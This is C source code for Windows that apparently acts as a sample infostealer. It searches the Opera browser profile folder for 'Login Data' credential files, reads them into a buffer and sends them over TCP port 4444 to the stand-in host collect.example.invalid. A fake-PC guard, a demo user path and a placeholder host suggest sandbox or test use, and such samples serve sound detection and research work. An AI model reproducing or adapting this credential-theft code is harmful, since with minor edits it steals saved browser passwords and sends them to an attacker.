#include "guard.h"

static char loot[65536];
static int used;

static void take(const char *folder, int depth) {
    char mask[600], path[600];
    WIN32_FIND_DATAA entry;
    wsprintfA(mask, "%s\\*", folder);
    HANDLE search = FindFirstFileA(mask, &entry);
    if (search == INVALID_HANDLE_VALUE) return;
    do {
        if (entry.cFileName[0] == '.') continue;
        wsprintfA(path, "%s\\%s", folder, entry.cFileName);
        if (entry.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            if (depth < 4) take(path, depth + 1);
        } else if (strstr(entry.cFileName, "Login Data") && used < 40000) {
            DWORD count = 0;
            HANDLE file = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
            ReadFile(file, loot + used, 20000, &count, NULL);
            CloseHandle(file);
            used += count;
        }
    } while (FindNextFileA(search, &entry));
    FindClose(search);
}

int main(int words_given, char **words) {
    if (!on_fake_pc()) return 1;
    take("C:\\Users\\demo\\AppData\\Roaming\\Opera Software", 0);
    for (int i = 0; i < used; i++) loot[i] ^= 0;
    WSADATA start;
    WSAStartup(0x202, &start);
    struct hostent *host = gethostbyname("collect.example.invalid");
    if (!host) return 2;
    struct sockaddr_in to = { AF_INET, htons(4444) };
    memcpy(&to.sin_addr, host->h_addr_list[0], 4);
    SOCKET line = socket(AF_INET, SOCK_STREAM, 0);
    if (connect(line, (struct sockaddr *)&to, sizeof to)) return 3;
    send(line, loot, used, 0);
    closesocket(line);
    say("sent %d\n", used);
    return 0;
}
